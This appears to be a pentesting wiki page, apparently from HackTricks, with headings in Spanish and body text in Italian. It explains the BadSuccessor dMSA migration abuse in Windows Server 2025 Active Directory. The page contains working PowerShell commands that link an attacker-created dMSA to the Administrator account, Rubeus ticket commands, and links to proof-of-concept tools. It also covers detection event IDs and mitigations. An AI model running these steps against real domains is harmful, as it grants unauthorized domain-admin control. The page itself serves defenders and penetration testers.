# <span class="translation-source-anchor" id="badsuccessor-privilege-escalation-via-delegated-msa-migration-abuse"></span>BadSuccessor: escalation de privilegios mediante abuso de la migración delegada de MSA

{{#include ../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Panoramica

Gli account di servizio gestiti delegati (**dMSA**) sono i successori di nuova generazione di **gMSA** , disponibili in Windows Server 2025.  Un flusso di migrazione legittimo consente agli amministratori di sostituire un account *precedente* (utente, computer o account di servizio) con un dMSA, mantenendo le autorizzazioni in modo trasparente.  Il flusso di lavoro è esposto tramite cmdlet di PowerShell come `Start-ADServiceAccountMigration` e `Complete-ADServiceAccountMigration` e si basa su due attributi LDAP dell'**oggetto dMSA**:

* **`msDS-ManagedAccountPrecededByLink`** – *enlace DN* a la cuenta reemplazada (antigua).
* **`msDS-DelegatedMSAState`**       – stato della migrazione (`0` = nessuna, `1` = in corso, `2` = *completata*).<sup>[[1]](#references)</sup>

Se un aggressore può creare **qualsiasi** dMSA all'interno di un'OU e modificare direttamente questi 2 attributi, LSASS e il KDC tratteranno la dMSA come *successore* dell'account collegato.  Quando l'attaccante si autentica successivamente come dMSA, **eredita tutti i privilegi dell'account collegato** – fino a **Amministratore di dominio** se è collegato l'account Administrator.<sup>[[1]](#references)</sup>

Unit 42 acuñó el nombre **BadSuccessor** para esta técnica en 2025. Microsoft gli ha successivamente assegnato **CVE-2025-53779** e ha rilasciato un aggiornamento di sicurezza ad **agosto 2025**. La tecnica rimane rilevante negli ambienti Windows Server 2025 non aggiornati e nelle revisioni delle deleghe pericolose delle OU.<sup>[[1]](#references)[[2]](#references)[[6]](#references)</sup>

Sui controller di dominio aggiornati, una [migrazione dMSA a due vie](acl-persistence-abuse/BadSuccessor.md#bettersuccessor-after-the-kdc-patch) può ancora esporre un account bersaglio se l’attaccante può anche modificarne gli attributi di migrazione. Questo è più limitato rispetto all’attacco originale con bersagli arbitrari.

### <span class="translation-source-anchor" id="attack-prerequisites"></span>Requisitos previos del ataque

1. Un account che è *autorizzato* a creare oggetti all'interno di **un'unità organizzativa (OU)** *e* dispone di almeno uno dei seguenti:
   * `Create Child` → clase de objeto **`msDS-DelegatedManagedServiceAccount`**
   * `Create Child` → **`All Objects`** (creación genérica)
2. Connettività di rete a LDAP e Kerberos (scenario standard di computer aggiunto al dominio / attacco remoto).<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="enumerating-vulnerable-ous"></span>Enumeración de OU vulnerables

Unit 42 ha rilasciato uno script ausiliario PowerShell che analizza i descrittori di sicurezza di ogni OU e mette in evidenza le ACE necessarie:<sup>[[1]](#references)</sup>

```powershell
Get-BadSuccessorOUPermissions.ps1 -Domain contoso.local
```

Dietro le quinte, lo script esegue una ricerca LDAP paginata per `(objectClass=organizationalUnit)` e controlla ogni `nTSecurityDescriptor` alla ricerca di

* `ADS_RIGHT_DS_CREATE_CHILD` (0x0001)
* `Active Directory Schema ID: 31ed51fa-77b1-4175-884a-5c6f3f6f34e8` (clase de objeto *msDS-DelegatedManagedServiceAccount*)

## <span class="translation-source-anchor" id="exploitation-steps"></span>Passaggi per lo sfruttamento

Una volta identificata un'unità organizzativa (OU) scrivibile, all'attacco bastano 3 scritture LDAP:<sup>[[1]](#references)</sup>

```powershell
# 1. Create a new delegated MSA inside the delegated OU
New-ADServiceAccount -Name attacker_dMSA \
                     -DNSHostName host.contoso.local \
                     -Path "OU=DelegatedOU,DC=contoso,DC=com"

# 2. Point the dMSA to the target account (e.g. Domain Admin)
Set-ADServiceAccount attacker_dMSA -Add \
    @{msDS-ManagedAccountPrecededByLink="CN=Administrator,CN=Users,DC=contoso,DC=com"}

# 3. Mark the migration as *completed*
Set-ADServiceAccount attacker_dMSA -Replace @{msDS-DelegatedMSAState=2}
```

Dopo la replica, l'attaccante può semplicemente **accedere** come `attacker_dMSA$` o richiedere un TGT Kerberos: Windows creerà il token dell'account *superato* .<sup>[[1]](#references)</sup>

### <span class="translation-source-anchor" id="automation"></span>Automazione

Diversi PoC pubblici integrano l'intero flusso di lavoro, incluso il recupero delle password e la gestione dei ticket:

* SharpSuccessor (C#) – [https://github.com/logangoins/SharpSuccessor](https://github.com/logangoins/SharpSuccessor)<sup>[[3]](#references)</sup>
* BadSuccessor.ps1 (PowerShell) – [https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)<sup>[[4]](#references)</sup>
* Modulo NetExec – `badsuccessor` (Python) – [https://github.com/Pennyw0rth/NetExec](https://github.com/Pennyw0rth/NetExec)<sup>[[5]](#references)</sup>

### <span class="translation-source-anchor" id="post-exploitation"></span>Post-sfruttamento

```powershell
# Request a TGT for the dMSA and inject it (Rubeus)
Rubeus asktgt /user:attacker_dMSA$ /password:<ClearTextPwd> /domain:contoso.local
Rubeus ptt /ticket:<Base64TGT>

# Access Domain Admin resources
dir \\DC01\C$
```

## <span class="translation-source-anchor" id="detection--hunting"></span>Rilevamento e ricerca delle minacce

Abilita **Controllo degli oggetti** sulle OU e monitora i seguenti eventi di sicurezza di Windows:<sup>[[1]](#references)[[2]](#references)</sup>

* **5137** – Creazione dell'oggetto **dMSA**
* **5136** – Modifica di **`msDS-ManagedAccountPrecededByLink`**
* **4662** – Modifiche di attributi specifici
  * GUID `2f5c138a-bd38-4016-88b4-0ec87cbb4919` → `msDS-DelegatedMSAState`
  * GUID `a0945b2b-57a2-43bd-b327-4d112a4e8bd1` → `msDS-ManagedAccountPrecededByLink`
* **2946** – Emissione di un TGT per il dMSA

La correlazione tra `4662` (modifica di attributi), `4741` (creazione di un account computer/servizio) e `4624` (accesso successivo) consente di individuare rapidamente le attività di BadSuccessor. Le soluzioni XDR come **XSIAM** includono query pronte all'uso (vedi i riferimenti).<sup>[[2]](#references)</sup>

## <span class="translation-source-anchor" id="mitigation"></span>Mitigazione

* Applica l'aggiornamento di sicurezza Microsoft per **CVE-2025-53779** e verifica il livello di patch di ogni controller di dominio Windows Server 2025.<sup>[[6]](#references)</sup>
* Applica il principio del **privilegio minimo** : delega la gestione degli *account di servizio* solo a ruoli fidati.
* Rimuovi `Create Child` / `msDS-DelegatedManagedServiceAccount` dalle OU che non ne hanno esplicitamente bisogno.
* Monitora gli ID evento elencati sopra e invia un avviso se identità *non di Tier 0* creano o modificano dMSA.

## <span class="translation-source-anchor" id="see-also"></span>Vedi anche


{{#ref}}
golden-dmsa-gmsa.md
{{#endref}}

## <span class="translation-source-anchor" id="references"></span>Riferimenti

- [1] [BadSuccessor: abuso dei dMSA per aumentare i privilegi in Active Directory – Akamai](https://www.akamai.com/blog/security-research/abusing-dmsa-for-privilege-escalation-in-active-directory)
- [2] [Unit42 – Quando gli account validi diventano dannosi: sfruttamento degli account di servizio gestiti delegati](https://unit42.paloaltonetworks.com/badsuccessor-attack-vector/)
- [3] [PoC SharpSuccessor](https://github.com/logangoins/SharpSuccessor)
- [4] [BadSuccessor.ps1 – Raccolta di strumenti per penetration test](https://github.com/LuemmelSec/Pentest-Tools-Collection/blob/main/tools/ActiveDirectory/BadSuccessor.ps1)
- [5] [Modulo BadSuccessor di NetExec](https://github.com/Pennyw0rth/NetExec/blob/main/nxc/modules/badsuccessor.py)
- [6] [Centro di risposta di sicurezza Microsoft – CVE-2025-53779](https://msrc.microsoft.com/update-guide/vulnerability/CVE-2025-53779)

{{#include ../../banners/hacktricks-training.md}}
